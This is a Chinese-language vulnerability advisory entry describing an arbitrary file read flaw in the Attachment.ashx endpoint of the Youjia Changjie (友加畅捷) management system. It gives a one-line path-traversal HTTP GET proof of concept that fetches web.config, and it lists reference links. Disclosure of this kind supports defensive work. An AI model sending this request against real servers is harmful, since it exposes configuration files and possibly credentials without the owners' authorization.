---
title: 友加畅捷管理系统 Attachment.ashx 存在文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: 友加畅捷
product: 友加畅捷管理系统
published: '2025-11-05'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10314.html
biupoc_url: https://poc.biu.life/ti/a-Q-T6gM950V6IK-iA9S8w4HC6iNM05FJ7xOfTq_JjXSUBkqrCPbmpVwosbdCsUb4jU4aR-2G7HJ3W9SsR87Os0QTQ6XVZv_S-9oC5Pd_wT-YrBKEZK9BHdk7jU
references:
- https://mrxn.net/jswz/youjiasoft-Attachment-file-read.html
- https://cn-sec.com/archives/4727577.html
- https://www.wlaqsys.com/archives/12830
- https://www.gm7.org/archives/19506
- https://www.ddpoc.com/DVB-2025-10314.html
- https://blog.anhunsec.cn/fx/32.html
- https://security.zone.ci/e/tags/index.php?page=1&tagname=ashx&line=25&tempid=11
---

# 友加畅捷管理系统 Attachment.ashx 存在文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a-Q-T6gM950V6IK-iA9S8w4HC6iNM05FJ7xOfTq_JjXSUBkqrCPbmpVwosbdCsUb4jU4aR-2G7HJ3W9SsR87Os0QTQ6XVZv_S-9oC5Pd_wT-YrBKEZK9BHdk7jU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：友加畅捷管理系统
- **收录日期**：2025-11-05
- **PoC 状态**：Public

## 描述

友加畅捷管理系统 Attachment.ashx 接口存在文件读取漏洞,攻击者可获取系统配置文件信息

## PoC

```http
GET /Controllers/ajax/Attachment.ashx?attachmentUrl=../../web.config HTTP/1.1
```

独立文件：[`pocs/2025/2025_友加畅捷管理系统-attachment-ashx-存在文件读取漏洞.http`](../../pocs/2025/2025_友加畅捷管理系统-attachment-ashx-存在文件读取漏洞.http)


## 参考链接

- https://mrxn.net/jswz/youjiasoft-Attachment-file-read.html
- https://cn-sec.com/archives/4727577.html
- https://www.wlaqsys.com/archives/12830
- https://www.gm7.org/archives/19506
- https://www.ddpoc.com/DVB-2025-10314.html
- https://blog.anhunsec.cn/fx/32.html
- https://security.zone.ci/e/tags/index.php?page=1&tagname=ashx&line=25&tempid=11
